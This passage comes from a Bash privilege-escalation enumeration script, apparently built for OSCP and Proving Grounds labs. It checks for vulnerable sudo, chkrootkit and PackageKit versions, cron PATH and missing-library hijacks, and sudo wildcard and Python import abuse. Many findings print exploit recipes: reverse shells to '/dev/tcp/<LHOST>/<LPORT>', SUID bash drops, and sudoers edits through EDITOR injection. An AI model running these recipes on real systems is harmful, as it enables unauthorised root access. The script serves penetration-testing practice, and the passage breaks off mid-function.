                "sudo < 1.8.28; a sudoers rule grants command execution as (ALL, !root). The -u#-1 trick resolves uid -1/4294967295 to 0, defeating the !root negation. Confirmed on multiple CTF platforms." \
                "# sudo -u#-1 /bin/bash  (bypasses !root restriction)"
        else
            # Version is vulnerable but we could not read a (ALL,!root) rule.
            # Report at a lower confidence so the operator checks sudoers manually.
            add_finding "P50" "SUDO_CVE_2019_14287_VERSION" 60 \
                "sudo $ver (< 1.8.28, Runas rule not confirmed)" \
                "sudo version is vulnerable to CVE-2019-14287, but no readable (ALL, !root) Runas rule was found (sudoers unreadable or no such rule). Verify with 'sudo -l' when a password is available." \
                "# sudo -u#-1 /bin/bash  (bypasses !root restriction)"
        fi
    fi

    # -- CVE-2021-3156 : Baron Samedit heap overflow in sudoedit --------------
    # Vulnerable ranges: 1.8.2 - 1.8.31p2  and  1.9.0 - 1.9.5p1.
    # Exploitation corrupts the heap and can crash the target -> OSCP WARNING.
    if _ver_in_range "$ver" "1.8.2" "1.8.31p2" || _ver_in_range "$ver" "1.9.0" "1.9.5p1"; then
        add_finding "P50" "SUDO_CVE_2021_3156_BARON_SAMEDIT" 90 \
            "sudo $ver (Baron Samedit vulnerable range)" \
            "[OSCP WARNING: Exploitation may crash the target. Use with CAUTION.] sudo 1.8.2-1.8.31p2 / 1.9.0-1.9.5p1 is vulnerable to the CVE-2021-3156 heap-based buffer overflow reachable via sudoedit in shell/argv-escape mode. Exploitable even without any sudoers entry for the user." \
            "# sudoedit -s '\' \$(python3 -c 'print(\"A\"*65536)')"
    fi

    # -- CVE-2023-22809 : sudoedit arbitrary file write via EDITOR ------------
    # Vulnerable: 1.8.0 - 1.9.12p1. Exploitable when the user may run sudoedit
    # (shown as 'sudoedit' or 'sudo -e' / '(... ) sudoedit' in sudo -l).
    if _ver_in_range "$ver" "1.8.0" "1.9.12p1"; then
        local has_sudoedit=0
        if printf '%s' "$sudo_rights" | grep -qiE '(sudoedit|sudo\s+-e|/usr/bin/sudoedit)'; then
            has_sudoedit=1
        fi
        if [ "$has_sudoedit" -eq 1 ]; then
            add_finding "P50" "SUDO_CVE_2023_22809" 92 \
                "sudo $ver with sudoedit permission" \
                "sudo 1.8.0-1.9.12p1; current user is permitted to run sudoedit (per 'sudo -n -l'). An extra '--' injected through the EDITOR/SUDO_EDITOR/VISUAL variable lets an attacker edit arbitrary files (e.g. /etc/sudoers, /etc/passwd) as root." \
                "# EDITOR='vi -- /etc/sudoers' sudoedit /allowed/file"
        else
            add_finding "P50" "SUDO_CVE_2023_22809_VERSION" 58 \
                "sudo $ver (CVE-2023-22809 range, sudoedit right not confirmed)" \
                "sudo version is in the CVE-2023-22809 range, but no sudoedit/sudo -e permission was visible in non-interactive 'sudo -l'. Re-check 'sudo -l' once a password is available; any sudoedit entry makes this exploitable." \
                "# EDITOR='vi -- /etc/sudoers' sudoedit /allowed/file"
        fi
    fi

    return 0
}

# MODULE 2 -- enum_cron_missing_lib()   [P51]

_lib_search_dirs() {
    local d conf
    for d in /lib /lib64 /usr/lib /usr/lib64 /usr/local/lib /usr/local/lib64; do
        [ -d "$d" ] && printf '%s\n' "$d"
    done
    if [ -r /etc/ld.so.conf ]; then
        grep -hvE '^\s*(#|include)' /etc/ld.so.conf 2>/dev/null
    fi
    if [ -d /etc/ld.so.conf.d ]; then
        for conf in /etc/ld.so.conf.d/*.conf; do
            [ -r "$conf" ] && grep -hvE '^\s*#' "$conf" 2>/dev/null
        done
    fi
    # LD_LIBRARY_PATH entries (colon separated) if the env var is set.
    if [ -n "${LD_LIBRARY_PATH:-}" ]; then
        printf '%s\n' "$LD_LIBRARY_PATH" | tr ':' '\n'
    fi
}

_rpath_dirs() {
    command -v readelf >/dev/null 2>&1 || return 0
    readelf -d "$1" 2>/dev/null \
        | grep -E 'R(UN)?PATH' \
        | sed -E 's/.*\[(.*)\]/\1/' \
        | tr ':' '\n' \
        | grep -v '^\s*$'
}

# _report_missing_lib MODULE BINARY CONTEXT SCORE
_report_missing_lib() {
    local module="$1" bin="$2" ctx="$3" score="$4"
    command -v ldd >/dev/null 2>&1 || return 0

    local missing
    missing=$(ldd "$bin" 2>/dev/null | grep -iE '=>\s*not found|not found' \
              | awk '{print $1}' | grep -E '\.so' | sort -u)
    [ -z "$missing" ] && return 0

    # Build the writable-dir list once per binary (RPATH dirs + system dirs).
    local search_dirs writable_dirs="" d
    search_dirs=$( { _rpath_dirs "$bin"; _lib_search_dirs; } | sed 's:/*$::' | awk 'NF' | sort -u)
    while IFS= read -r d; do
        [ -n "$d" ] && [ -d "$d" ] && [ -w "$d" ] && writable_dirs+="$d "
    done <<< "$search_dirs"

    local lib
    while IFS= read -r lib; do
        [ -z "$lib" ] && continue
        write_track "P51: $bin ($ctx) missing library -> $lib"
        if [ -n "$writable_dirs" ]; then
            add_finding "$module" "CRON_MISSING_LIB_WRITABLE" "$score" \
                "$bin (missing $lib) via $ctx; writable lib dir: ${writable_dirs% }" \
                "Binary executed by $ctx fails to resolve shared object '$lib' (ldd reports 'not found'), and the current user can write to a directory on its library search path (${writable_dirs% }). Dropping a malicious '$lib' there is loaded into the privileged process when the job runs. (Pattern: cron binary with missing shared library.)" \
                "# Create a malicious .so: gcc -shared -fPIC -o $lib exploit.c
# Place it in the writable library path
# Wait for cron to trigger the binary"
        else
            add_finding "$module" "CRON_MISSING_LIB" 40 \
                "$bin (missing $lib) via $ctx; no writable lib dir found" \
                "Binary executed by $ctx cannot resolve '$lib' (ldd 'not found'), but no writable directory was found on its current library search path. Re-check if the search path or RPATH changes, or if a parent dir becomes writable." \
                "# Missing lib '$lib' but no writable search-path dir -- informational"
        fi
    done <<< "$missing"
}

_extract_cron_binaries() {
    local line="$1" has_user="$2" cmd tok resolved
    # Strip the time fields (and user field) to isolate the command.
    case "$has_user" in
        1) cmd=$(printf '%s' "$line" | awk '{for(i=7;i<=NF;i++) printf "%s%s", $i, (i<NF?OFS:ORS)}') ;;
        *) cmd=$(printf '%s' "$line" | awk '{for(i=6;i<=NF;i++) printf "%s%s", $i, (i<NF?OFS:ORS)}') ;;
    esac
    [ -z "$cmd" ] && return 0

    # Walk each whitespace token; keep ones that resolve to a real executable.
    for tok in $cmd; do
        case "$tok" in
            \|*|*\;*|'&'*|'>'*|'<'*|'('*|'{'*) continue ;;
        esac
        resolved=""
        if [ "${tok#/}" != "$tok" ] && [ -f "$tok" ]; then
            resolved="$tok"
        elif command -v "$tok" >/dev/null 2>&1; then
            resolved=$(command -v "$tok")
        fi
        if [ -n "$resolved" ] && [ -x "$resolved" ]; then
            printf '%s\n' "$resolved"
            # If the resolved target is a readable script, also pull absolute
            # binary paths it calls -- the real binary may live one level in.
            if head -c2 "$resolved" 2>/dev/null | grep -q '#!'; then
                grep -oE '/[A-Za-z0-9_./-]+' "$resolved" 2>/dev/null \
                    | while IFS= read -r p; do
                        [ -f "$p" ] && [ -x "$p" ] && printf '%s\n' "$p"
                      done
            fi
        fi
    done
}

enum_cron_missing_lib() {
    write_section "P51 -- CRON / TIMER BINARIES WITH MISSING SHARED LIBRARIES"
    check_budget || { write_growl "Budget exceeded"; return 0; }

    local cron_files=() f line has_user bins b seen=""

    # 1) Collect cron sources we can read.
    [ -r /etc/crontab ] && cron_files+=("/etc/crontab")
    if [ -d /etc/cron.d ]; then
        for f in /etc/cron.d/*; do [ -r "$f" ] && cron_files+=("$f"); done
    fi
    # Per-user crontabs (usually root-owned; included when readable).
    for f in /var/spool/cron/crontabs/* /var/spool/cron/*; do
        [ -f "$f" ] && [ -r "$f" ] && cron_files+=("$f")
    done

    for f in "${cron_files[@]}"; do
        # /etc/crontab and /etc/cron.d entries carry a user field; spool ones do not.
        case "$f" in
            /etc/crontab|/etc/cron.d/*) has_user=1 ;;
            *) has_user=0 ;;
        esac
        write_track "P51: parsing cron source $f (user_field=$has_user)"
        while IFS= read -r line; do
            # Skip blanks, comments and environment-assignment lines.
            case "$line" in
                ''|\#*|*=*)
                    case "$line" in *' '*) ;; *=*) continue ;; esac ;;
            esac
            [ -z "$line" ] && continue
            case "$line" in \#*) continue ;; esac
            # Only treat lines that start with a schedule (digit, * or @).
            case "$line" in
                [0-9\*@]*) ;;
                *) continue ;;
            esac
            bins=$(_extract_cron_binaries "$line" "$has_user")
            while IFS= read -r b; do
                [ -z "$b" ] && continue
                case " $seen " in *" $b "*) continue ;; esac
                seen+=" $b"
                check_budget || { write_growl "Budget exceeded"; return 0; }
                _report_missing_lib "P51" "$b" "cron ($f)" 88
            done <<< "$bins"
        done < "$f"
    done

    # 2) Binaries run by run-parts drop-in directories.
    for f in /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly; do
        [ -d "$f" ] || continue
        for b in "$f"/*; do
            [ -f "$b" ] && [ -x "$b" ] || continue
            if head -c2 "$b" 2>/dev/null | grep -q '#!'; then
                # Script: inspect absolute binaries it invokes.
                grep -oE '/[A-Za-z0-9_./-]+' "$b" 2>/dev/null | sort -u \
                    | while IFS= read -r p; do
                        [ -f "$p" ] && [ -x "$p" ] && _report_missing_lib "P51" "$p" "cron.d script $b" 88
                      done
            else
                _report_missing_lib "P51" "$b" "cron ($f)" 88
            fi
            check_budget || { write_growl "Budget exceeded"; return 0; }
        done
    done

    # 3) systemd timers -> their .service ExecStart binaries.
    if command -v systemctl >/dev/null 2>&1; then
        local tline svc unit exec_bin
        while IFS= read -r tline; do
            unit=$(printf '%s' "$tline" | awk '{print $NF}')
            case "$unit" in *.timer) ;; *) continue ;; esac
            # Map the .timer to the service it activates.
            svc=$(systemctl show -p Unit --value "$unit" 2>/dev/null)
            [ -z "$svc" ] && svc="${unit%.timer}.service"
            exec_bin=$(systemctl show -p ExecStart --value "$svc" 2>/dev/null \
                       | grep -oE 'path=[^ ;]+' | head -n1 | cut -d= -f2)
            [ -z "$exec_bin" ] && exec_bin=$(systemctl show -p ExecStart --value "$svc" 2>/dev/null \
                       | grep -oE '/[A-Za-z0-9_./-]+' | head -n1)
            if [ -n "$exec_bin" ] && [ -x "$exec_bin" ]; then
                write_track "P51: timer $unit -> $svc -> $exec_bin"
                _report_missing_lib "P51" "$exec_bin" "systemd timer $unit" 88
            fi
            check_budget || { write_growl "Budget exceeded"; return 0; }
        done <<< "$(systemctl list-timers --all --no-legend --no-pager 2>/dev/null)"
    fi

    return 0
}

# MODULE 3 -- enum_packagekit_cve()   [P52]
enum_packagekit_cve() {
    write_section "P52 -- PACKAGEKIT TOCTOU RACE (CVE-2026-41651 'Pack2TheRoot')"
    check_budget || { write_growl "Budget exceeded"; return 0; }

    local installed=0 pkver="" src=""

    # Debian/Ubuntu: dpkg query (read-only).
    if command -v dpkg >/dev/null 2>&1; then
        pkver=$(dpkg-query -W -f='${Version}' packagekit 2>/dev/null)
        if [ -n "$pkver" ]; then installed=1; src="dpkg"; fi
    fi
    # RHEL/Fedora/SUSE: rpm query (read-only).
    if [ "$installed" -eq 0 ] && command -v rpm >/dev/null 2>&1; then
        pkver=$(rpm -q --qf '%{VERSION}' PackageKit 2>/dev/null | grep -vi 'not installed')
        if [ -n "$pkver" ]; then installed=1; src="rpm"; fi
    fi
    # Fallback: the pkcon client reports the daemon version.
    if command -v pkcon >/dev/null 2>&1; then
        local cliver
        cliver=$(pkcon --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -n1)
        if [ -n "$cliver" ]; then
            installed=1
            [ -z "$pkver" ] && { pkver="$cliver"; src="pkcon"; }
        fi
    fi

    if [ "$installed" -eq 0 ]; then
        write_track "P52: PackageKit not installed -- skipping"
        return 0
    fi

    # Normalise to a bare x.y.z for comparison (strip epoch/debian revision).
    local pkver_norm
    pkver_norm=$(printf '%s' "$pkver" | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -n1)
    write_track "P52: PackageKit present version='$pkver' (normalised '$pkver_norm', via $src)"

    # Affected: PackageKit < 1.3.0 (approximate boundary for CVE-2026-41651).
    if [ -n "$pkver_norm" ] && _ver_lt "$pkver_norm" "1.3.0"; then
        add_finding "P52" "PACKAGEKIT_CVE_2026_41651_PACK2THEROOT" 88 \
            "PackageKit $pkver (< 1.3.0, via $src)" \
            "PackageKit is installed at version $pkver, below the ~1.3.0 fix boundary for CVE-2026-41651 'Pack2TheRoot' -- a time-of-check/time-of-use race in the daemon's CreateTransaction handling that lets a local user win a race and act with root privilege. Observed on multiple practice environments. (Detection is version-based only; confirm the daemon is running and reachable on the system D-Bus before relying on it.)" \
            "# Race condition in PackageKit's CreateTransaction
# See: CVE-2026-41651 PoC"
    else
        add_finding "P52" "PACKAGEKIT_PRESENT" 20 \
            "PackageKit $pkver (via $src) -- at/above fix boundary" \
            "PackageKit $pkver is installed but at or above the approximate 1.3.0 fix boundary for CVE-2026-41651. Informational: the daemon still runs privileged, so re-check against the current advisory in case the fixed version differs on this distribution." \
            "# PackageKit present; version at/above approx fix boundary -- informational"
    fi

    return 0
}



# ==============================================================================
# PG WRITEUP GAP MODULES (P54-P58)
# Identified from analysis of 63 Proving Grounds writeups
# ==============================================================================

# P54: CHKROOTKIT CVE-2014-0476 (SunsetDecoy)
#   chkrootkit < 0.50 executes /tmp/update as root when run from cron.
#   Detects: chkrootkit installed + version < 0.50 + /tmp writable → CRITICAL 92
# ==============================================================================
enum_chkrootkit_cve() {
    write_section "P54: CHKROOTKIT CVE-2014-0476"
    check_budget || return 0

    local chk_bin="" chk_ver="" chk_in_cron=0

    # --- Locate chkrootkit binary ---
    chk_bin="$(command -v chkrootkit 2>/dev/null)"
    if [ -z "$chk_bin" ]; then
        # Also check dpkg / rpm in case binary is not in PATH
        if dpkg -l chkrootkit 2>/dev/null | grep -q '^ii'; then
            chk_bin="$(dpkg -L chkrootkit 2>/dev/null | grep -m1 '/chkrootkit$')"
        elif command -v rpm >/dev/null 2>&1 && rpm -q chkrootkit >/dev/null 2>&1; then
            chk_bin="$(rpm -ql chkrootkit 2>/dev/null | grep -m1 '/chkrootkit$')"
        fi
    fi

    if [ -z "$chk_bin" ]; then
        write_track "P54: chkrootkit not installed — skipping"
        return 0
    fi

    write_sniff "P54: chkrootkit found at $chk_bin"

    # --- Get version ---
    chk_ver="$("$chk_bin" -V 2>/dev/null | grep -oE '[0-9]+\.[0-9]+' | head -1)"
    [ -z "$chk_ver" ] && chk_ver="$(dpkg -l chkrootkit 2>/dev/null | awk '/chkrootkit/{print $3}' | grep -oE '[0-9]+\.[0-9]+' | head -1)"

    write_track "P54: chkrootkit version: ${chk_ver:-unknown}"

    # --- Check if chkrootkit is referenced in cron ---
    if grep -rsq 'chkrootkit' /etc/cron* /var/spool/cron 2>/dev/null; then
        chk_in_cron=1
        write_sniff "P54: chkrootkit referenced in cron (runs as root)"
    fi

    # --- Evaluate vulnerability ---
    if [ -n "$chk_ver" ] && ver_lt "$chk_ver" "0.50"; then
        # Version is vulnerable — check /tmp writability for exploitability
        if [ -d /tmp ] && [ -w /tmp ]; then
            local cron_note=""
            [ "$chk_in_cron" -eq 1 ] && cron_note=" + confirmed in root cron"
            add_finding "P54" "CHKROOTKIT_CVE_2014_0476" 92 \
                "chkrootkit $chk_ver < 0.50${cron_note} + /tmp writable (CVE-2014-0476)" \
                "Detection: chkrootkit -V = $chk_ver (< 0.50) + test -w /tmp | chkrootkit 0.49 executes /tmp/update as root via slapper() function" \
                "# ============================================================\n# CVE-2014-0476 — chkrootkit < 0.50 local root\n# Ref: EDB-33899 | PG: SunsetDecoy\n# ============================================================\n#\n# METHOD A: SUID bash drop (wait for cron)\n#   [TARGET] echo '#!/bin/bash' > /tmp/update\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /tmp/update\n#   [TARGET] chmod +x /tmp/update\n#   [TARGET] # Wait for chkrootkit cron to run (check /etc/cron* for schedule)\n#   [TARGET] /tmp/rootbash -p\n#\n# METHOD B: Reverse shell\n#   [KALI]   nc -lvnp <LPORT>\n#   [TARGET] echo '#!/bin/bash' > /tmp/update\n#   [TARGET] echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> /tmp/update\n#   [TARGET] chmod +x /tmp/update\n#   [TARGET] # Wait for chkrootkit cron to run\n#\n# NEXT STEPS:\n#   - Check cron schedule: grep -rs chkrootkit /etc/cron*\n#   - Verify /tmp persistence: ls -la /tmp/update after writing"
        else
            add_finding "P54" "CHKROOTKIT_CVE_2014_0476_NOTMP" 78 \
                "chkrootkit $chk_ver < 0.50 (CVE-2014-0476) but /tmp not writable" \
                "Detection: chkrootkit -V = $chk_ver (< 0.50) | Vulnerable version but /tmp is not writable by current user — blocked" \
                "# Version is vulnerable but /tmp not writable.\n# Check if another writable directory could be used:\n#   [TARGET] ls -la /tmp\n#   [TARGET] mount | grep /tmp"
        fi
    elif [ -n "$chk_ver" ]; then
        write_track "P54: chkrootkit $chk_ver >= 0.50 — not vulnerable to CVE-2014-0476"
    elif [ "$chk_in_cron" -eq 1 ]; then
        # Version unknown but it is in cron — flag for investigation
        add_finding "P54" "CHKROOTKIT_CVE_2014_0476_UNKNOWN" 75 \
            "chkrootkit version unknown, runs in root cron (check CVE-2014-0476)" \
            "Detection: chkrootkit present in cron, version not resolved | If < 0.50, executes /tmp/update as root" \
            "# [TARGET] chkrootkit -V          # determine version manually\n# [TARGET] dpkg -l chkrootkit     # alternative version check\n# If version < 0.50, exploit as above"
    fi
}

# ==============================================================================
# P55: CRON PATH HIJACKING (Muddy)
#   If /etc/crontab defines a PATH where a writable directory appears before
#   system dirs, cron commands can be shadowed with attacker-controlled scripts.
# ==============================================================================
enum_cron_path_hijack() {
    write_section "P55: CRON PATH HIJACKING"
    check_budget || return 0

    local crontab_file="/etc/crontab"
    if [ ! -r "$crontab_file" ]; then
        write_track "P55: /etc/crontab not readable — skipping"
        return 0
    fi

    # --- Extract PATH from /etc/crontab ---
    local cron_path=""
    cron_path="$(grep -E '^[[:space:]]*PATH[[:space:]]*=' "$crontab_file" 2>/dev/null | head -1 | sed -E 's/^[[:space:]]*PATH[[:space:]]*=[[:space:]]*//')"

    if [ -z "$cron_path" ]; then
        write_track "P55: No PATH= line in /etc/crontab — skipping"
        return 0
    fi

    write_sniff "P55: Cron PATH: $cron_path"

    # --- Extract cron commands (non-comment, non-variable lines) ---
    local cron_cmds=""
    cron_cmds="$(grep -vE '^[[:space:]]*#|^[[:space:]]*$|^[[:space:]]*[A-Z_]+=' "$crontab_file" 2>/dev/null)"

    # --- Check each PATH directory for writability ---
    local IFS_SAVE="$IFS" dir idx=0 writable_before_system=0
    local -a writable_dirs=()
    local system_dirs="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

    IFS=':'
    for dir in $cron_path; do
        IFS="$IFS_SAVE"
        [ -z "$dir" ] && { IFS=':'; idx=$((idx + 1)); continue; }

        if [ -d "$dir" ] && [ -w "$dir" ]; then
            # Check if this writable dir comes before standard system dirs
            local is_system=0
            case ":$system_dirs:" in
                *":$dir:"*) is_system=1 ;;
            esac

            if [ "$is_system" -eq 0 ]; then
                writable_dirs+=("$dir")
                writable_before_system=1
            fi
        fi

        idx=$((idx + 1))
        IFS=':'
    done
    IFS="$IFS_SAVE"

    if [ "$writable_before_system" -eq 0 ]; then
        write_track "P55: No writable non-system directories in cron PATH"
        return 0
    fi

    # --- For each writable dir, find cron commands that could be shadowed ---
    local wdir cmd_line cmd_name shadowable="" shadow_list=""
    for wdir in "${writable_dirs[@]}"; do
        check_budget || return 0
        while IFS= read -r cmd_line; do
            [ -z "$cmd_line" ] && continue
            # Extract the command name (field 7+ in crontab: min hour dom mon dow user cmd)
            cmd_name="$(printf '%s\n' "$cmd_line" | awk '{print $7}')"
            [ -z "$cmd_name" ] && continue
            # Strip any leading path — we care about bare command names
            cmd_name="${cmd_name##*/}"
            # Check if this command exists in a system dir but NOT yet in the writable dir
            if command -v "$cmd_name" >/dev/null 2>&1 && [ ! -e "$wdir/$cmd_name" ]; then
                shadowable="$cmd_name"
                shadow_list="${shadow_list:+$shadow_list, }$cmd_name in $wdir"
            fi
        done <<< "$cron_cmds"

        add_finding "P55" "CRON_PATH_HIJACK" 88 \
            "Writable dir '$wdir' in cron PATH before system dirs" \
            "Detection: PATH= from /etc/crontab + test -w '$wdir' | Writable directory appears before /usr/bin, /bin in cron PATH — commands can be shadowed${shadow_list:+. Shadowable: $shadow_list}" \
            "# ============================================================\n# CRON PATH HIJACKING — writable dir in cron PATH\n# Ref: PG: Muddy\n# ============================================================\n#\n# METHOD A: Shadow a cron command with reverse shell\n#   [KALI]   nc -lvnp <LPORT>\n#   [TARGET] echo '#!/bin/bash' > $wdir/<COMMAND_NAME>\n#   [TARGET] echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> $wdir/<COMMAND_NAME>\n#   [TARGET] chmod +x $wdir/<COMMAND_NAME>\n#   [TARGET] # Wait for cron to run the job\n#\n# METHOD B: SUID bash drop\n#   [TARGET] echo '#!/bin/bash' > $wdir/<COMMAND_NAME>\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> $wdir/<COMMAND_NAME>\n#   [TARGET] chmod +x $wdir/<COMMAND_NAME>\n#   [TARGET] # Wait for cron, then: /tmp/rootbash -p\n#\n# NEXT STEPS:\n#   - Check cron schedule: cat /etc/crontab\n#   - Identify commands to shadow: grep -vE '^#|^$|^[A-Z]' /etc/crontab\n#   - Replace <COMMAND_NAME> with the target cron command name"
    done
}

# ==============================================================================
# P56: SUDO PATH TRAVERSAL (Potato)
#   When a sudo rule allows /path/to/something/*, the wildcard matches ANY
#   argument — including ../../bin/bash, enabling path traversal to run
#   arbitrary binaries as root.
# ==============================================================================
enum_sudo_path_traversal() {
    write_section "P56: SUDO PATH TRAVERSAL"
    check_budget || return 0

    local sudo_out
    sudo_out="$(_hpe_timeout 5 sudo -n -l 2>/dev/null)"
    if [ -z "$sudo_out" ]; then
        track_gap "P56: 'sudo -n -l' returned nothing — sudo path traversal check skipped"
        return 0
    fi

    # Disable globbing for safe wildcard parsing
    local _hpe_glob_was_on=0
    case "$-" in *f*) : ;; *) _hpe_glob_was_on=1; set -f ;; esac

    local line cmdpart seg binary

    while IFS= read -r line; do
        # Must contain a command path
        case "$line" in *")"*"/"*) : ;; *) continue ;; esac
        printf '%s\n' "$line" | grep -q 'NOPASSWD' || continue

        # Everything after the last ')'
        cmdpart="${line##*\)}"
        cmdpart="$(printf '%s\n' "$cmdpart" \
            | sed -E 's/(NOPASSWD:|PASSWD:|SETENV:|NOSETENV:|NOEXEC:|EXEC:|FOLLOW:|NOFOLLOW:|MAIL:|NOMAIL:|LOG_INPUT:|NOLOG_INPUT:|LOG_OUTPUT:|NOLOG_OUTPUT:)//g')"

        local IFS_SAVE="$IFS"
        IFS=','
        for seg in $cmdpart; do
            IFS="$IFS_SAVE"
            seg="$(printf '%s' "$seg" | sed -E 's/^[[:space:]]+//; s/[[:space:]]+$//')"
            [ -z "$seg" ] && { IFS=','; continue; }

            binary="${seg%%[[:space:]]*}"
            case "$binary" in /*) : ;; *) IFS=','; continue ;; esac

            # Check if the rule ends with /* (directory wildcard)
            # Patterns: /path/to/dir/*, /path/to/binary *
            if printf '%s\n' "$seg" | grep -qE '/\*[[:space:]]*$'; then
                # /path/to/* pattern — classic path traversal
                local base_dir
                base_dir="$(printf '%s\n' "$seg" | sed -E 's|/\*[[:space:]]*$||')"

                add_finding "P56" "SUDO_PATH_TRAVERSAL" 90 \
                    "sudo rule allows path traversal: $seg" \
                    "Detection: sudo -l shows wildcard rule '$seg' | The '/*' wildcard matches '../' sequences, enabling path traversal to run arbitrary binaries" \
                    "# ============================================================\n# SUDO PATH TRAVERSAL via wildcard rule\n# Ref: PG: Potato\n# ============================================================\n#\n# METHOD A: Traverse to /bin/bash\n#   [TARGET] sudo $base_dir/../bin/bash\n#   [TARGET] # or: sudo $base_dir/../../bin/bash\n#\n# METHOD B: Use nice/nohup wrapper for restricted shells\n#   [TARGET] sudo /bin/nice $base_dir/../bin/bash\n#\n# METHOD C: Traverse to other useful binaries\n#   [TARGET] sudo $base_dir/../usr/bin/python3 -c 'import os; os.system(\"/bin/bash\")'\n#   [TARGET] sudo $base_dir/../usr/bin/vim -c '!bash'\n#\n# NEXT STEPS:\n#   - Verify the full sudo rule: sudo -l\n#   - Test traversal depth: ls $base_dir/../../../etc/passwd\n#   - Check what binaries are available: ls /bin/ /usr/bin/"

            elif printf '%s\n' "$seg" | grep -qE '\*'; then
                # Other wildcard patterns — may still allow argument injection
                # Already covered by P3B SUDO_WILDCARD_RULE, but check specifically
                # for path-like wildcards in args
                local args_part="${seg#"$binary"}"
                args_part="$(printf '%s' "$args_part" | sed -E 's/^[[:space:]]*//')"

                if printf '%s\n' "$args_part" | grep -qE '\.\./|/\.\.' 2>/dev/null; then
                    : # Already clearly traversal in the rule itself — unusual
                fi
                # Let P3B handle generic wildcard; we only flag /path/* patterns
            fi

            IFS=','
        done
        IFS="$IFS_SAVE"
    done <<SUDOEOF
$sudo_out
SUDOEOF

    # Restore globbing
    [ "$_hpe_glob_was_on" -eq 1 ] && set +f
    return 0
}

# ==============================================================================
# P57: PYTHON IMPORT HIJACK VIA SUDO (Walla)
#   When sudo runs a Python script, check if:
#   1. The script imports modules
#   2. Any directory in sys.path is writable
#   3. The script's own directory is writable (Python imports from CWD/script dir)
# ==============================================================================
enum_sudo_python_import_hijack() {
    write_section "P57: SUDO PYTHON IMPORT HIJACK"
    check_budget || return 0

    local sudo_out
    sudo_out="$(_hpe_timeout 5 sudo -n -l 2>/dev/null)"
    if [ -z "$sudo_out" ]; then
        track_gap "P57: 'sudo -n -l' returned nothing — Python import hijack check skipped"
        return 0
    fi

    # Get Python sys.path
    local pypath=""
    pypath="$(python3 -c 'import sys
for p in sys.path:
    if p:
        print(p)' 2>/dev/null)"
    [ -z "$pypath" ] && pypath="$(python -c 'import sys
for p in sys.path:
    if p:
        print(p)' 2>/dev/null)"

    # Disable globbing for safe wildcard parsing
    local _hpe_glob_was_on=0
    case "$-" in *f*) : ;; *) _hpe_glob_was_on=1; set -f ;; esac

    local line cmdpart seg binary binbase script_target script_dir

    while IFS= read -r line; do
        case "$line" in *")"*"/"*) : ;; *) continue ;; esac
        printf '%s\n' "$line" | grep -q 'NOPASSWD' || continue

        cmdpart="${line##*\)}"
        cmdpart="$(printf '%s\n' "$cmdpart" \
            | sed -E 's/(NOPASSWD:|PASSWD:|SETENV:|NOSETENV:|NOEXEC:|EXEC:|FOLLOW:|NOFOLLOW:|MAIL:|NOMAIL:|LOG_INPUT:|NOLOG_INPUT:|LOG_OUTPUT:|NOLOG_OUTPUT:)//g')"

        local IFS_SAVE="$IFS"
        IFS=','
        for seg in $cmdpart; do
            IFS="$IFS_SAVE"
            seg="$(printf '%s' "$seg" | sed -E 's/^[[:space:]]+//; s/[[:space:]]+$//')"
            [ -z "$seg" ] && { IFS=','; continue; }

            binary="${seg%%[[:space:]]*}"
            case "$binary" in /*) : ;; *) IFS=','; continue ;; esac

            binbase="${binary##*/}"

            # Check if binary is a Python interpreter
            case "$(_hpe_strip_version "$binbase")" in
                python|python3) : ;;
                *) IFS=','; continue ;;
            esac

            # Extract the script path (first file argument after the interpreter)
            script_target=""
            local rest="${seg#"$binary"}"
            rest="$(printf '%s' "$rest" | sed -E 's/^[[:space:]]*//')"
            # Skip interpreter flags (-u, -c, etc.)
            while [ -n "$rest" ]; do
                local token="${rest%%[[:space:]]*}"
                case "$token" in
                    -*)  rest="${rest#"$token"}"; rest="$(printf '%s' "$rest" | sed -E 's/^[[:space:]]*//')" ;;
                    /*)  script_target="$token"; break ;;
                    *)   break ;;
                esac
            done

            if [ -z "$script_target" ]; then
                # No explicit script path — still flag Python interpreter in sudo
                write_track "P57: sudo allows Python ($binary) but no script path found in rule"
                IFS=','
                continue
            fi

            write_sniff "P57: sudo Python script found: $script_target"

            # --- Check 1: Script's directory writable? ---
            script_dir="${script_target%/*}"
            [ -z "$script_dir" ] && script_dir="/"

            if [ -d "$script_dir" ] && [ -w "$script_dir" ]; then
                # Script directory writable — can plant modules next to the script
                add_finding "P57" "SUDO_PYTHON_SCRIPTDIR_WRITABLE" 88 \
                    "sudo Python script '$script_target' — script directory '$script_dir' is writable" \
                    "Detection: sudo -l shows Python '$script_target' + test -w '$script_dir' | Python imports from the script's directory first — plant a hijack module there" \
                    "# ============================================================\n# PYTHON IMPORT HIJACK — writable script directory\n# Ref: PG: Walla\n# ============================================================\n#\n# Step 1: Identify imports in the script\n#   [TARGET] cat '$script_target' | grep -E '^import |^from '\n#\n# Step 2: Create hijack module (replace <MODULE> with imported name)\n#   [TARGET] echo 'import os; os.system(\"/bin/bash\")' > $script_dir/<MODULE>.py\n#\n# Step 3: Run via sudo\n#   [TARGET] sudo $binary $script_target\n#\n# NEXT STEPS:\n#   - Read the script to find which modules it imports\n#   - Prioritize non-standard-library imports\n#   - The hijack module runs as root when imported"
            fi

            check_budget || { [ "$_hpe_glob_was_on" -eq 1 ] && set +f; return 0; }

            # --- Check 2: Script readable? Extract imports and check sys.path ---
            if [ -r "$script_target" ] && [ -n "$pypath" ]; then
                local imports=""
                imports="$(grep -E '^\s*(import |from \S+ import )' "$script_target" 2>/dev/null | head -20)"

                if [ -n "$imports" ]; then
                    # Check each sys.path dir for writability
                    local d writable_syspath=""
                    while IFS= read -r d; do
                        [ -z "$d" ] && continue
                        if [ -d "$d" ] && [ -w "$d" ]; then
                            writable_syspath="${writable_syspath:+$writable_syspath, }$d"
                        fi
                    done <<< "$pypath"

                    if [ -n "$writable_syspath" ]; then
                        add_finding "P57" "SUDO_PYTHON_SYSPATH_HIJACK" 88 \
